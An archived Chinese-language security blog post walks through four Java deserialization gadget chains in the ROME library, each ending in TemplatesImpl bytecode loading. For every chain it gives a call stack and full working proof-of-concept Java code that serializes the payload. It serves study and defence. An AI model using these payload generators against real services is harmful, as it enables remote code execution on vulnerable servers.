---
title: java反序列化ROME原生链
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2025/03/01/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96ROME%E5%8E%9F%E7%94%9F%E9%93%BE
published_at: '2025-03-01'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: 环境配置：jdk 8u66 123456789101112<dependencies> <dependency> <groupId>rome</groupId> <artifactId>rome</artifactId> <version>1.0</versio
license: 版权归原作者所有
content_hash: sha256:e622d425e6b6bf350043c85a9215f88a9383844bd6836f02bdb26d0dd27e6dbf
---

> **原文标题**：java反序列化ROME原生链
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2025/03/01/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96ROME%E5%8E%9F%E7%94%9F%E9%93%BE>
> **发布日期**：2025-03-01 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境配置：

jdk 8u66

```xml
<dependencies>
    <dependency>
        <groupId>rome</groupId>
        <artifactId>rome</artifactId>
        <version>1.0</version>
    </dependency>
    <dependency>
        <groupId>org.javassist</groupId>  <--非必要-->
        <artifactId>javassist</artifactId>
        <version>3.25.0-GA</version>
    </dependency>
</dependencies>
```

## 链子寻找

ROME反序列链的本质是组件里的`ToStringBean::toString`可以调用任意getter方法。

![ToStringBean_toString](./images/01.webp)

例如调`TemplatesImpl::getOutputProperties()`就是代码执行，于是问题转换成如何调任意类的toString方法。

### hashmap链

看到EqualsBean类的hashCode方法：

![hashCode](./images/02.webp)

![EqualsBean](./images/03.webp)

这里hashCode方法调用了beanHashCode方法，这里面又调用了任意类的toString方法。

那现在只需要调任意类的hashCode方法就行了。

这里是在HashMap的readObject就会直接调hash方法，然后调任意类的hashCode方法，只需要提前把类put进去即可。

![hashmap_readobject](./images/04.webp)

![hash](./images/05.webp)

调用栈：

```avrasm
getOutputProperties:507, TemplatesImpl (com.sun.org.apache.xalan.internal.xsltc.trax)
invoke0:-1, NativeMethodAccessorImpl (sun.reflect)
invoke:62, NativeMethodAccessorImpl (sun.reflect)
invoke:43, DelegatingMethodAccessorImpl (sun.reflect)
invoke:497, Method (java.lang.reflect)
toString:137, ToStringBean (com.sun.syndication.feed.impl)
toString:116, ToStringBean (com.sun.syndication.feed.impl)
beanHashCode:193, EqualsBean (com.sun.syndication.feed.impl)
hashCode:176, EqualsBean (com.sun.syndication.feed.impl)
hash:338, HashMap (java.util)
readObject:1397, HashMap (java.util)
invoke0:-1, NativeMethodAccessorImpl (sun.reflect)
invoke:62, NativeMethodAccessorImpl (sun.reflect)
invoke:43, DelegatingMethodAccessorImpl (sun.reflect)
invoke:497, Method (java.lang.reflect)
invokeReadObject:1058, ObjectStreamClass (java.io)
readSerialData:1900, ObjectInputStream (java.io)
readOrdinaryObject:1801, ObjectInputStream (java.io)
readObject0:1351, ObjectInputStream (java.io)
readObject:371, ObjectInputStream (java.io)
unserialize:57, Main
main:24, Main
```

#### poc

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import com.sun.syndication.feed.impl.ToStringBean;
import javassist.ClassPool;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {
        byte[] bytes = ClassPool.getDefault().get(calc.class.getName()).toBytecode();
        TemplatesImpl templatesimpl = (TemplatesImpl) getTemplates(bytes);

        ToStringBean toStringBean = new ToStringBean(Templates.class,templatesimpl);
        EqualsBean equalsBean = new EqualsBean(ToStringBean.class,toStringBean);
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put(equalsBean, "114514");

        String a = serialize(hashMap);
        unserialize(a);
    }

    //生成一个templates，参数为需要加载的恶意类字节码
    public static Object getTemplates(byte[] bytes) throws Exception {
        Templates templates = new TemplatesImpl();
        setValue(templates, "_bytecodes", new byte[][]{bytes});
        setValue(templates, "_name", "Infernity");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        return templates;
    }
    //反射改值
    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //提供需要序列化的类，返回base64后的字节码
    public static String serialize(Object obj) throws IOException {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        objectOutputStream.writeObject(obj);
        String poc = Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
        return poc;
    }

    //提供base64后的字节码，进行反序列化
    public static void unserialize(String exp) throws IOException,ClassNotFoundException{
        byte[] bytes = Base64.getDecoder().decode(exp);
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        objectInputStream.readObject();
    }

}
```

### HashTable链

在ObjectBean类的hashCode方法中，调用了EqualsBean类的beanHashCode方法：

![beanHashCode1](./images/06.webp)

![beanHashCode2](./images/07.webp)

这里可以调用任意类的toString，现在要找还有什么类能调用任意类hashCode，还是在readObject方法里，

![hashtable_readobject](./images/08.webp)

跟进reconstitutionPut方法，这里调了hashCode方法。

![reconstitutionPut](./images/09.webp)

#### poc

```java
public static void main(String[] args) throws Exception {
        byte[] bytes = ClassPool.getDefault().get(calc.class.getName()).toBytecode();
        TemplatesImpl templatesimpl = (TemplatesImpl) getTemplates(bytes);

        ToStringBean toStringBean = new ToStringBean(Templates.class,templatesimpl);
        ObjectBean objectBean = new ObjectBean(ToStringBean.class,toStringBean);

        Hashtable hashtable = new Hashtable();
        hashtable.put(objectBean,"Infernity");

        String a = serialize(hashtable);
        //unserialize(a);
    }
```

### BadAttributeValueExpException链

之前Fastjson原生反序列化中提到过BadAttributeValueExpException可以调用任意类toString，这里不再说了

#### poc

```java
public static void main(String[] args) throws Exception {
    byte[] bytes = ClassPool.getDefault().get(calc.class.getName()).toBytecode();
    TemplatesImpl templatesimpl = (TemplatesImpl) getTemplates(bytes);

    ToStringBean toStringBean = new ToStringBean(Templates.class,templatesimpl);
    Object obj = BadAttributeValueExpException_to_anytoString(toStringBean);

    String a = serialize(obj);
    unserialize(a);
}

//BadAttributeValueExpException触发任意类toString
public static Object BadAttributeValueExpException_to_anytoString(Object anyobj_toString) throws Exception {
    BadAttributeValueExpException BadAttributeValueExpException = new BadAttributeValueExpException(null);
    setValue(BadAttributeValueExpException,"val", anyobj_toString);
    return BadAttributeValueExpException;
}
```

### xString链

之前研究fastjson原生反序列化的时候就提到过

HashMap.readObject() -> 任意equals() -> 任意toString()

#### poc

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xpath.internal.objects.XString;
import com.sun.syndication.feed.impl.ToStringBean;
import javassist.ClassPool;

import javax.xml.transform.Templates;

import static com.Utils.Util.*;

public class test {
    public static void main(String[] args) throws Exception {
        byte[] bytes = ClassPool.getDefault().get(calc.class.getName()).toBytecode();
        TemplatesImpl templates = (TemplatesImpl) getTemplates(bytes);

        XString xString = new XString("Infernity");
        ToStringBean toStringBean = new ToStringBean(Templates.class, templates);

        Object obj = HashMap_to_anyequals_to_anytoString(xString, toStringBean);

        String ser = serialize(obj);
        unserialize(ser);
    }

    //HashMap.readObject() -> 任意equals() -> 任意toString()
    public static Object HashMap_to_anyequals_to_anytoString(Object anyobj_equals,Object anyobj_toString) throws Exception{

        HashMap hashMap1 = new HashMap();
        HashMap hashMap2 = new HashMap();
        // 这里的顺序很重要，不然在调用equals方法时可能调用的是JSONArray.equals(XString)
        hashMap1.put("yy", anyobj_toString);
        hashMap1.put("zZ", anyobj_equals);
        hashMap2.put("yy", anyobj_equals);
        hashMap2.put("zZ", anyobj_toString);

        HashMap map = makeMap(hashMap1, hashMap2);
        return map;
    }
}
```

参考文章：

<https://www.cnblogs.com/jasper-sec/p/17880622.html>
